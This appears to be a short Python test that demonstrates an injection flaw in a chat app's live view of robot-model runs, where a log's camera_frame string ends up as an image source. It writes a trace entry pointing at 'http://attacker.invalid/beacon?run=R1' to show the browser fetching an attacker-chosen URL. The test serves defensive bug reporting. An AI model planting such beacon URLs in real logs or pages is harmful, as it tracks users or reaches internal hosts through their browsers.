"""The VLA live view passes a step log's camera_frame through if it is any string; the page sets it as <img src>.
A frame written by a model/environment process on the remote machine can be an http(s) URL, so the user's browser
fetches an attacker-chosen URL (beacon / request to an internal host) while watching the live view."""
import json, threading
from pathlib import Path
from harness import setup
tmp, remote, trr = setup("b15")
from testbed.chat_ui import ChatApp
from test_chat_agent import ScriptedLLM
app = ChatApp(ScriptedLLM(), out_dir=tmp / "runs")
folder = tmp / "runs" / "R1-x"; (folder / "live" / "runs" / "00-baseline").mkdir(parents=True)
(folder / "live" / "runs" / "00-baseline" / "trace.jsonl").write_text(json.dumps(
    {"phase": "model", "step": 0, "camera_frame": "http://attacker.invalid/beacon?run=R1", "command": [0.1]}) + "\n")
app.runs["R1"] = {"state": "running", "folder": folder, "request": {"model_type": "vla"}, "events": []}
print(app.live_view("R1", "live/runs/00-baseline/trace.jsonl")["steps"][0]["frame"])
